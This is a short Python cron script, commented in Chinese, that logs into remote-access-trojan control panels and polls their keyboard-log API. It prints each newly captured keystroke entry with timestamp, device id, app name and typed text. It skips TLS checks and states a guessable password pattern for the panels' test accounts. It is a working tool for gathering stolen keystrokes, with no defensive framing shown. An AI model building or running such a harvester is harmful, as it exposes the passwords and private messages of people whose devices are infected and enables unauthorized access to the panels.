#!/usr/bin/env python3
"""远控面板键盘记录增量监控（cron no_agent 用）。

用法：填 PANELS 后挂 cron —— 只打印新增行，空输出=不推送。
状态文件记录每面板已见 max(id)，首次运行静默建基线。
"""
import json, os

import requests, urllib3

urllib3.disable_warnings()
STATE = os.environ.get("RAT_KB_STATE", "/tmp/rat_kb_state.json")

# (tag, base_url, username, password) —— 测试实例口令规律 <username>@123
PANELS = [
    # ("test019", "https://test019.example.com", "test01803", "test01803@123"),
]


def load_state():
    try:
        return json.load(open(STATE))
    except Exception:
        return {}


def main():
    st, out = load_state(), []
    s = requests.Session()
    s.trust_env = False
    for tag, host, user, pw in PANELS:
        try:
            r = s.post(host + "/api/auth/login",
                       json={"username": user, "password": pw},
                       verify=False, timeout=20)
            tok = (r.json() or {}).get("token")
            if not tok:
                continue
            r = s.get(host + "/api/logs/keyboard",
                      headers={"Authorization": "Bearer " + tok},
                      params={"page": 1, "limit": 50}, verify=False, timeout=25)
            rows = (r.json() or {}).get("data") or []
        except Exception:
            continue
        last = int(st.get(tag, 0))
        fresh = [x for x in rows if int(x.get("id") or 0) > last]
        if fresh:
            st[tag] = max(int(x.get("id") or 0) for x in fresh)
            for x in sorted(fresh, key=lambda y: int(y.get("id") or 0)):
                out.append("[%s] %s dev=%s app=%s | %s" % (
                    tag, str(x.get("createdAt"))[:19], str(x.get("deviceId"))[:8],
                    x.get("appName"), (x.get("inputText") or "")[:200]))
    os.makedirs(os.path.dirname(STATE) or ".", exist_ok=True)
    json.dump(st, open(STATE, "w"))
    if out:
        print("NEW KEYSTROKES (%d)" % len(out))
        print("\n".join(out[-40:]))


if __name__ == "__main__":
    main()
